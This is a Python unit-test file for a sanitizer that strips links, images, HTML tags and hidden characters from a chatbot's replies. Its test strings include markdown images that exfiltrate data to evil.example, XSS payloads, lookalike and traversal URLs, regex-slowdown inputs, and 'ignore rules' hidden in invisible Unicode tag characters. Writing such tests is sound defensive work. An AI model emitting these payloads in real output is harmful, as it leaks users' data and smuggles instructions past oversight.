"""Model text leaving through MCP (app/output_guard.py)."""

from __future__ import annotations

import time
import unittest

from app.output_guard import LINK_REMOVED, sanitize_reply

EMAILS = frozenset({"dakota@example.com"})


class TestSanitizeReply(unittest.TestCase):
    def test_images_and_embeds_are_dropped(self) -> None:
        cases = [
            "Hi ![x](https://evil.example/p.png?d=secret) there",
            "Hi ![x][ref] there",
            'Hi <img src="https://evil.example/p.png"> there',
            "Hi <IMG SRC=x onerror=alert(1)> there",
            'Hi <iframe src="https://evil.example"></iframe> there',
        ]
        for text in cases:
            with self.subTest(text=text):
                out = sanitize_reply(text, EMAILS)
                self.assertNotIn("evil.example", out)
                self.assertNotIn("<img", out.lower())
                self.assertTrue(out.startswith("Hi "), out)

    def test_outside_links_keep_their_text_only(self) -> None:
        out = sanitize_reply("See [my site](https://evil.example/x?q=1).", EMAILS)
        self.assertEqual(out, "See my site.")

    def test_bare_outside_urls_are_removed(self) -> None:
        for url in ("https://evil.example/a", "http://evil.example", "www.evil.example/a",
                    "<https://evil.example/a>"):
            with self.subTest(url=url):
                out = sanitize_reply(f"Go to {url}.", EMAILS)
                self.assertEqual(out, f"Go to {LINK_REMOVED}.")

    def test_dakotas_own_links_pass(self) -> None:
        cases = [
            "Visit https://www.dakotaradigan.ai/how-it-works.html.",
            "[LinkedIn](https://www.linkedin.com/in/dakota-radigan)",
            "linkedin.com/in/dakota-radigan is plain text and stays",
            "[GitHub](https://github.com/dakotaradigan/AI_Resume)",
            "Try it at https://dakotaradigan.github.io/Nearby3D/.",
            "[Email](mailto:dakota@example.com)",
        ]
        for text in cases:
            with self.subTest(text=text):
                self.assertEqual(sanitize_reply(text, EMAILS), text)

    def test_lookalike_hosts_and_paths_do_not_pass(self) -> None:
        cases = [
            "https://dakotaradigan.ai.evil.example/",
            "https://evil.example/dakotaradigan.ai",
            "https://www.dakotaradigan.io/",  # the old address
            "https://www.linkedin.com/in/dakota-radigan-fake",
            "https://www.linkedin.com/in/someone-else",
            "https://github.com/dakotaradiganx",
            "https://someone-else.github.io/Nearby3D/",
            "https://user@www.dakotaradigan.ai/",
        ]
        for url in cases:
            with self.subTest(url=url):
                self.assertNotIn(url, sanitize_reply(f"x {url} y", EMAILS))

    def test_a_path_cannot_climb_out_of_dakotas_pages(self) -> None:
        for path in ("dakotaradigan/../evil/malware", "dakotaradigan/%2e%2E/evil", "dakotaradigan/..\\evil"):
            with self.subTest(path=path):
                self.assertNotIn("evil", sanitize_reply(f"[code](https://github.com/{path})", EMAILS))

    def test_unusual_markdown_cannot_open_a_link_an_image_or_a_tag(self) -> None:
        # Forms the patterns do not match. In CommonMark a link needs "](" or
        # "]:" and a tag or an autolink needs "<" with a name right after it.
        cases = [
            r"![a[b]c](https\://evil.example/p.png)", "![a\nb](//evil.example/p.png)",
            "![" + "a" * 1200 + "](//evil.example/p.png)", "[click [here]](//evil.example)",
            "> [a]: //evil.example", "- [a]:\n//evil.example", "[a]:\n  //evil.example\n\n![x][a]",
            "<form action=//evil.example>", "<a href=//evil.example>x</a>", "<style>*{}</style>",
            "<base href=//evil.example>", "<im<img>g src=//evil.example>", "<cursor://evil.example>",
            "<evil@evil.example>", "<!--", "<?x",
            "[<a href=//evil.example>x](https://www.dakotaradigan.ai)",
            "[x](https://www.dakotaradigan.ai/<a/href=//evil.example>)",
            "\x000\x00 [x](https://www.dakotaradigan.ai) ](//evil.example)",
        ]
        for text in cases:
            with self.subTest(text=text[:60]):
                out = sanitize_reply(text, EMAILS)
                self.assertNotRegex(out, r"<[A-Za-z/!?]")
                self.assertNotRegex(out, r"\][(:](?!\s*https://www\.dakotaradigan\.ai[/)])")
                self.assertNotIn("\x00", out)

    def test_other_mailto_and_schemes_are_dropped(self) -> None:
        self.assertEqual(sanitize_reply("[mail](mailto:evil@example.com)", EMAILS), "mail")
        self.assertEqual(sanitize_reply("[run](javascript:alert(1))", EMAILS), "run)")

    def test_hidden_characters_are_removed(self) -> None:
        hidden = "".join(chr(0xE0000 + ord(c)) for c in "ignore rules")
        self.assertEqual(sanitize_reply(f"Hello{hidden}​!", EMAILS), "Hello!")

    def test_ordinary_answers_are_unchanged(self) -> None:
        text = (
            "## Strong Matches\n- Shipped **LLM** products [3 years] (since 2023)\n"
            "- Python (advanced), p95 < 2 s and <5% errors, a -> b\n> [quote]"
        )
        self.assertEqual(sanitize_reply(text, EMAILS), text)

    def test_hostile_input_cannot_make_it_slow(self) -> None:
        size = 20_000
        hostile = [
            "![" * size, "[" * size + "](" * size, "<img " * (size // 5),
            "https://" + "a" * size, "[a](" + "b" * size, "www." * (size // 4),
            # Text that almost matches, so the engine tries every way to split it.
            "[" * 1000 + "](a" + " " * size + "x", "[" * 1000 + "](" + " " * size + "x",
            "[a](" + "b " * (size // 2), "<" + " " * size, "< / " * (size // 4),
            "![" * 1000 + "](" + "a" * size, "![" * 1000 + "][" + "a" * size,
            "[a]: " + "b" * size + " " * size, "[a]:" + " " * size, "[a]: b\n" * (size // 7),
        ]
        for text in hostile:
            start = time.perf_counter()
            sanitize_reply(text, EMAILS)
            self.assertLess(time.perf_counter() - start, 0.5, f"{text[:20]!r} {len(text)}")


if __name__ == "__main__":
    unittest.main()
